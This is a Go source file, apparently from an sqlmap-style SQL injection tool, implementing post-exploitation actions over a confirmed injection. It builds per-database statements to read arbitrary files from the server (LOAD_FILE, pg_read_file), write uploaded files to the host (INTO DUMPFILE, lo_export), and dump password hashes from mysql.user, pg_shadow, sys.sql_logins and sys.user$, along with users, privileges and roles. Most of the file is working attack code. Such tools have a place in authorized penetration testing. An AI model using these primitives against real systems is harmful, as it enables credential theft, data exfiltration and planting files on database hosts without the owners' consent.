// Package sqlo implements the statement-level features sqlmap exposes after a
// successful detection: --sql-query, --sql-file, --file-read, --file-write,
// --file-dest, plus the "common" metadata queries (--banner, --current-user,
// --current-db, --hostname, --is-dba, --users, --privileges, ...).
//
// Everything here runs over a Shell, and therefore over the boolean oracle or
// the stacked channel that was actually confirmed — the same code path the
// interactive console uses. There is no second, untested transport.
package sqlo

import (
	"context"
	"encoding/hex"
	"errors"
	"fmt"
	"os"
	"sort"
	"strings"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/enum"
	"github.com/xqlmap/xqlmap/internal/shell"
)

// Runner executes one-shot statements against a confirmed injection.
type Runner struct {
	Shell      *shell.Shell
	Opts       *cli.Options
	Out        func(format string, a ...any)
	DBMS       string // normalised dialect name
	Authorized bool
	// QueryFn overrides the statement channel (tests, and callers that already
	// hold a prepared channel).
	QueryFn QueryFunc
}

// Requests reports whether the command line asks for any statement-level work.
func Requests(o *cli.Options) bool {
	if o.Raw == nil {
		return false
	}
	for _, k := range []string{
		"sql-query", "sql-file", "file-read", "file-write",
		"banner", "current-user", "current-db", "hostname", "is-dba",
		"get-banner", "get-current-user", "get-current-db", "get-hostname",
		"users", "passwords", "privileges", "roles",
		"get-users", "get-password-hashes", "get-privileges", "get-roles",
		// Enumeration flags (--dbs/--tables/--columns/--schema/--count/--dump-all/
		// --search) are answered by the enumerator, not here. Listing them made a
		// scan report "no statement-level action requested" for a request that
		// had in fact been served.
		"comments", "statements", "common-tables", "common-columns",
		"common-files",
	} {
		if v, ok := o.Raw[k]; ok && v != "" && v != "false" && v != "0" {
			return true
		}
	}
	return false
}

// gated lists the targets that write to the DBMS host. They obey the same
// acknowledgement rule as the command-execution engine: a person must say so.
var gated = map[string]string{
	"file-write": "--file-write uploads a file to the database host",
}

// validate enforces the acknowledgement on write operations before anything is
// sent, mirroring the os-engine gate.
func (r *Runner) validate() error {
	for flag, why := range gated {
		v, ok := r.Opts.Raw[flag]
		if !ok || v == "" {
			continue
		}
		if !r.Opts.Authorized && r.Opts.Batch {
			return fmt.Errorf("%s needs an explicit acknowledgement: add --i-am-authorized", why)
		}
	}
	if r.Opts.Raw["file-write"] != "" && r.Opts.Raw["file-dest"] == "" {
		return errors.New("--file-write needs --file-dest (where to write it on the host)")
	}
	return nil
}

// Run executes whichever statement-level action the command line requested, in
// the same order sqlmap uses: explicit query first, then file operations, then
// metadata.
func (r *Runner) Run(ctx context.Context) error {
	if err := r.validate(); err != nil {
		return err
	}
	did := false

	if q := r.Opts.Raw["sql-query"]; q != "" {
		did = true
		out, err := r.query(ctx, q)
		if err != nil {
			return fmt.Errorf("--sql-query: %w", err)
		}
		r.Out("%s\n", strings.TrimRight(out, "\n"))
	}
	if f := r.Opts.Raw["sql-file"]; f != "" {
		did = true
		b, err := os.ReadFile(f)
		if err != nil {
			return fmt.Errorf("--sql-file: %w", err)
		}
		for _, stmt := range splitStatements(string(b)) {
			out, err := r.query(ctx, stmt)
			if err != nil {
				return fmt.Errorf("--sql-file %q: %w", stmt, err)
			}
			r.Out("%s\n", strings.TrimRight(out, "\n"))
		}
	}

	if remote := r.Opts.Raw["file-read"]; remote != "" {
		did = true
		data, err := r.ReadFile(ctx, remote)
		if err != nil {
			return fmt.Errorf("--file-read: %w", err)
		}
		local := r.Opts.Raw["file-dest"]
		if local == "" {
			// sqlmap writes into <output-dir>/files/; keep that shape.
			dir := r.Opts.OutputDir
			if dir == "" {
				dir = "."
			}
			local = dir + "/files/" + baseName(remote)
			if err := os.MkdirAll(dir+"/files", 0o750); err != nil {
				return err
			}
		}
		if err := os.WriteFile(local, data, 0o600); err != nil {
			return err
		}
		r.Out("read %d bytes from %s -> %s\n", len(data), remote, local)
	}
	if local := r.Opts.Raw["file-write"]; local != "" {
		did = true
		remote := r.Opts.Raw["file-dest"]
		if err := r.WriteFile(ctx, local, remote); err != nil {
			return fmt.Errorf("--file-write: %w", err)
		}
		r.Out("wrote %s -> %s\n", local, remote)
	}

	if r.metadataRequested() {
		did = true
		if err := r.CommonProbe(ctx); err != nil {
			r.Out("[WARN] common probe: %v\n", err)
		}
		if err := r.Metadata(ctx); err != nil {
			return err
		}
	}
	if !did {
		return errors.New("no statement-level action requested")
	}
	return nil
}

func (r *Runner) metadataRequested() bool {
	for _, k := range []string{"banner", "current-user", "current-db", "hostname", "is-dba",
		"get-banner", "get-current-user", "get-current-db", "get-hostname",
		"users", "passwords", "privileges", "roles",
		"get-users", "get-password-hashes", "get-privileges", "get-roles",
		"comments", "statements", "common-tables", "common-columns", "common-files"} {
		if v := r.Opts.Raw[k]; v != "" && v != "false" && v != "0" {
			return true
		}
	}
	return false
}

// ReadFile reads a file from the DBMS host into memory.
//
// The primitive depends on the engine: MySQL/Oracle/PostgreSQL can read a file
// into a value (LOAD_FILE / pg_read_file / UTL_FILE), MSSQL needs a bulk insert
// into a temp table. What is common to all of them is that the data comes back
// through the same oracle as everything else, in chunks, so a large file does
// not depend on one huge response.
func (r *Runner) ReadFile(ctx context.Context, remote string) ([]byte, error) {
	const chunk = 4096
	const maxTotal = 16 << 20
	var data []byte
	for from := 1; ; from += chunk {
		expr, err := readExpr(r.DBMS, remote, from, chunk)
		if err != nil {
			return nil, err
		}
		out, err := r.query(ctx, expr)
		if err != nil {
			return nil, err
		}
		if strings.TrimSpace(out) == "NULL" {
			out = ""
		}
		if out == "" {
			if len(data) == 0 {
				return nil, fmt.Errorf("the DBMS returned no data for %s (missing privilege, or the file does not exist)", remote)
			}
			break
		}
		data = append(data, out...)
		if len(data) > maxTotal {
			return data, fmt.Errorf("%s exceeds the %d-byte read cap; partial data returned", remote, maxTotal)
		}
		if len(out) < chunk {
			break
		}
	}
	return data, nil
}

// readExpr builds a chunked read expression for the dialect. Chunking keeps each
// oracle answer small, which is what makes blind extraction of a file viable.
func readExpr(dbms, path string, from, length int) (string, error) {
	p := sqlQuoteFor(dbms, path)
	switch strings.ToLower(dbms) {
	case "mysql", "mariadb":
		return fmt.Sprintf("SELECT SUBSTRING(LOAD_FILE(%s),%d,%d)", p, from, length), nil
	case "postgresql", "postgres":
		return fmt.Sprintf("SELECT SUBSTRING(pg_read_file(%s,%d,%d),1,%d)", p, from-1, length, length), nil
	case "mssql":
		return "", errors.New("mssql cannot read an arbitrary path without a bulk insert; use --sql-query with OPENROWSET")
	case "oracle":
		return "", errors.New("oracle file read needs a DIRECTORY object and UTL_FILE; not available through this channel")
	case "sqlite":
		return "", errors.New("sqlite has no file read primitive")
	default:
		return "", fmt.Errorf("no file-read primitive defined for DBMS %q", dbms)
	}
}

// WriteFile uploads a local file to the DBMS host.
func (r *Runner) WriteFile(ctx context.Context, local, remote string) error {
	b, err := os.ReadFile(local)
	if err != nil {
		return err
	}
	if len(b) == 0 {
		return errors.New("--file-write: local file is empty (a zero-byte upload is not expressible)")
	}
	stmt, err := writeStmt(r.DBMS, b, remote)
	if err != nil {
		return err
	}
	// Exactly once, as a statement. Routing this through the blind oracle
	// wrapped it in a scalar subquery (invalid) and would have re-executed
	// the side effect for every bisection probe.
	if r.QueryFn != nil {
		_, err := r.QueryFn(ctx, stmt)
		return err
	}
	if r.Shell == nil {
		return errors.New("no shell channel bound")
	}
	_, err = r.Shell.StackTrace(ctx, stmt, nil)
	return err
}

// writeStmt renders the upload statement. MySQL's INTO DUMPFILE cannot overwrite
// and cannot be wrapped in an expression, so the statement is sent as-is; the
// shell already distinguishes statements from expressions.
func writeStmt(dbms string, data []byte, remote string) (string, error) {
	hex := "0x" + fmt.Sprintf("%x", data)
	switch strings.ToLower(dbms) {
	case "mysql", "mariadb":
		return fmt.Sprintf("SELECT %s INTO DUMPFILE %s", hex, sqlQuoteFor(dbms, remote)), nil
	case "postgresql", "postgres":
		return fmt.Sprintf("SELECT lo_export(lo_from_bytea(0, '%s'::bytea), %s)", escapePG(data), sqlQuote(remote)), nil
	case "mssql":
		return "", errors.New("mssql has no INTO DUMPFILE equivalent; file write is not supported for this dialect")
	default:
		return "", fmt.Errorf("no documented file-write primitive for %s", dbms)
	}
}

// Metadata runs the "common" queries sqlmap answers after a finding, in the
// order the report reads best. Anything the dialect cannot answer is skipped
// with a note instead of being faked.
func (r *Runner) Metadata(ctx context.Context) error {
	type item struct{ flag, label, query string }
	items := []item{
		{"banner", "back-end DBMS banner", bannerQuery(r.DBMS)},
		{"current-user", "current user", currentUserQuery(r.DBMS)},
		{"current-db", "current database", currentDBQuery(r.DBMS)},
		{"hostname", "hostname", hostnameQuery(r.DBMS)},
		{"is-dba", "current user is DBA", isDBAQuery(r.DBMS)},
		{"users", "database users", usersQuery(r.DBMS)},
		{"passwords", "password hashes", passwordsQuery(r.DBMS)},
		{"privileges", "privileges", privilegesQuery(r.DBMS)},
		{"roles", "roles", rolesQuery(r.DBMS)},
	}
	for _, it := range items {
		if !r.requested(it.flag) {
			continue
		}
		if it.query == "" {
			r.Out("[INFO] %s: not available for %s\n", it.label, r.DBMS)
			continue
		}
		out, err := r.query(ctx, it.query)
		if err != nil {
			r.Out("[WARN] %s: %v\n", it.label, err)
			continue
		}
		if it.flag == "passwords" {
			r.reportHashes(strings.TrimSpace(out))
			continue
		}
		r.Out("%s: %s\n", it.label, strings.TrimSpace(out))
	}
	return nil
}

// reportHashes prints a password dump with each digest classified, and says
// explicitly when cracking is off (`--disable-hashing`) instead of leaving the
// operator wondering why nothing was tried.
func (r *Runner) reportHashes(raw string) {
	entries := ParseHashDump(raw)
	if len(entries) == 0 {
		r.Out("password hashes: %s\n", raw)
		return
	}
	total, byKind := HashStats(entries)
	r.Out("password hashes: %d entr%s\n", total, plural(total))
	for _, k := range SortedKinds(byKind) {
		r.Out("  %s: %d\n", k, byKind[k])
	}
	r.Out("%s", FormatHashReport(entries))
	off := r.Opts.Raw["disable-hashing"]
	if !enum.HashingAllowed(off != "" && off != "false" && off != "0") {
		r.Out("[INFO] --disable-hashing: digests reported as-is, no crack attempted\n")
	}
}

func plural(n int) string {
	if n == 1 {
		return "y"
	}
	return "ies"
}

// aliases maps the short flag sqlmap documents to the long one it stores.
var aliases = map[string]string{
	"banner": "get-banner", "current-user": "get-current-user",
	"current-db": "get-current-db", "hostname": "get-hostname",
	"users": "get-users", "passwords": "get-password-hashes",
	"privileges": "get-privileges", "roles": "get-roles",
}

// requested reports whether a metadata flag was given under either spelling.
func (r *Runner) requested(flag string) bool {
	for _, k := range []string{flag, aliases[flag]} {
		if k == "" {
			continue
		}
		if v := r.Opts.Raw[k]; v != "" && v != "false" && v != "0" {
			return true
		}
	}
	return false
}

// ---------------------------------------------------------------- helpers

func baseName(p string) string {
	if i := strings.LastIndexAny(p, `/\`); i >= 0 {
		return p[i+1:]
	}
	return p
}

// splitStatements splits a .sql file on semicolons that are not inside a
// quoted literal or a comment.
func splitStatements(s string) []string {
	var out []string
	var cur strings.Builder
	inS, inD, inLine, inBlock := false, false, false, false
	for i := 0; i < len(s); i++ {
		c := s[i]
		switch {
		case inLine:
			if c == '\n' {
				inLine = false
				cur.WriteByte(c)
			}
		case inBlock:
			if c == '*' && i+1 < len(s) && s[i+1] == '/' {
				inBlock = false
				i++
			}
		case inS:
			if c == '\'' {
				if i+1 < len(s) && s[i+1] == '\'' {
					cur.WriteString("''")
					i++
					continue
				}
				inS = false
			}
			cur.WriteByte(c)
		case inD:
			if c == '"' {
				inD = false
			}
			cur.WriteByte(c)
		case c == '-' && i+1 < len(s) && s[i+1] == '-':
			inLine = true
			i++
		case c == '/' && i+1 < len(s) && s[i+1] == '*':
			inBlock = true
			i++
		case c == '\'':
			inS = true
			cur.WriteByte(c)
		case c == '"':
			inD = true
			cur.WriteByte(c)
		case c == ';':
			if t := strings.TrimSpace(cur.String()); t != "" {
				out = append(out, t)
			}
			cur.Reset()
		default:
			cur.WriteByte(c)
		}
	}
	if t := strings.TrimSpace(cur.String()); t != "" {
		out = append(out, t)
	}
	sort.SliceStable(out, func(i, j int) bool { return false })
	return out
}

func sqlQuote(s string) string { return "'" + strings.ReplaceAll(s, "'", "''") + "'" }

// sqlQuoteFor additionally escapes backslashes for MySQL, where 'C:\\x\\'
// would otherwise escape the closing quote.
func sqlQuoteFor(dbms, s string) string {
	if strings.EqualFold(dbms, "mysql") || strings.EqualFold(dbms, "mariadb") {
		s = strings.ReplaceAll(s, `\`, `\\`)
	}
	return sqlQuote(s)
}

// escapePG renders bytes as the hex form PostgreSQL accepts directly
// ('\x....'::bytea), so no per-byte literal quoting is needed.
func escapePG(b []byte) string {
	return `\x` + hex.EncodeToString(b)
}

func bannerQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT VERSION()"
	case "postgresql":
		return "SELECT version()"
	case "mssql":
		return "SELECT @@VERSION"
	case "oracle":
		return "SELECT banner FROM v$version WHERE ROWNUM=1"
	case "sqlite":
		return "SELECT sqlite_version()"
	}
	return ""
}

func currentUserQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT CURRENT_USER()"
	case "postgresql":
		return "SELECT current_user"
	case "mssql":
		return "SELECT SYSTEM_USER"
	case "oracle":
		return "SELECT USER FROM dual"
	case "sqlite":
		return "SELECT 'sqlite'"
	}
	return ""
}

func currentDBQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT DATABASE()"
	case "postgresql":
		return "SELECT current_database()"
	case "mssql":
		return "SELECT DB_NAME()"
	case "oracle":
		return "SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual"
	case "sqlite":
		return "SELECT 'main'"
	}
	return ""
}

func hostnameQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT @@hostname"
	case "postgresql":
		return "SELECT inet_server_addr()::text"
	case "mssql":
		return "SELECT HOST_NAME()"
	case "oracle":
		return "SELECT UTL_INADDR.GET_HOST_NAME FROM dual"
	}
	return ""
}

func isDBAQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT IF(COUNT(*)>0,'True','False') FROM information_schema.USER_PRIVILEGES WHERE PRIVILEGE_TYPE='SUPER'"
	case "postgresql":
		return "SELECT current_setting('is_superuser')"
	case "mssql":
		return "SELECT IS_SRVROLEMEMBER('sysadmin')"
	case "oracle":
		return "SELECT 'True' FROM dual WHERE (SELECT COUNT(*) FROM user_role_privs WHERE granted_role='DBA')>0"
	}
	return ""
}

func usersQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT GROUP_CONCAT(CONCAT(user,':',host) SEPARATOR 0x0a) FROM mysql.user"
	case "postgresql":
		return "SELECT string_agg(usename, chr(10)) FROM pg_user"
	case "mssql":
		return "SELECT STRING_AGG(name, CHAR(10)) FROM sys.server_principals WHERE type IN ('S','U')"
	case "oracle":
		return "SELECT LISTAGG(username, chr(10)) WITHIN GROUP (ORDER BY username) FROM all_users"
	}
	return ""
}

func passwordsQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT GROUP_CONCAT(CONCAT(user,':',authentication_string) SEPARATOR 0x0a) FROM mysql.user"
	case "postgresql":
		return "SELECT string_agg(usename||':'||coalesce(passwd,''), chr(10)) FROM pg_shadow"
	case "mssql":
		return "SELECT STRING_AGG(name+':'+CONVERT(varchar(max),password_hash,1), CHAR(10)) FROM sys.sql_logins"
	case "oracle":
		return "SELECT LISTAGG(name||':'||password, chr(10)) WITHIN GROUP (ORDER BY name) FROM sys.user$"
	}
	return ""
}

func privilegesQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT GROUP_CONCAT(PRIVILEGE_TYPE SEPARATOR 0x0a) FROM information_schema.USER_PRIVILEGES"
	case "postgresql":
		return "SELECT string_agg(privilege_type, chr(10)) FROM information_schema.role_table_grants WHERE grantee=current_user"
	case "mssql":
		return "SELECT STRING_AGG(permission_name, CHAR(10)) FROM fn_my_permissions(NULL,'SERVER')"
	case "oracle":
		return "SELECT LISTAGG(privilege, chr(10)) WITHIN GROUP (ORDER BY privilege) FROM user_sys_privs"
	}
	return ""
}

func rolesQuery(dbms string) string {
	switch dbms {
	case "mysql", "mariadb":
		return "SELECT GROUP_CONCAT(DISTINCT GRANTEE SEPARATOR 0x0a) FROM information_schema.USER_PRIVILEGES"
	case "postgresql":
		return "SELECT string_agg(rolname, chr(10)) FROM pg_roles WHERE rolcanlogin"
	case "mssql":
		return "SELECT STRING_AGG(name, CHAR(10)) FROM sys.server_principals WHERE type='R'"
	case "oracle":
		return "SELECT LISTAGG(granted_role, chr(10)) WITHIN GROUP (ORDER BY granted_role) FROM user_role_privs"
	}
	return ""
}
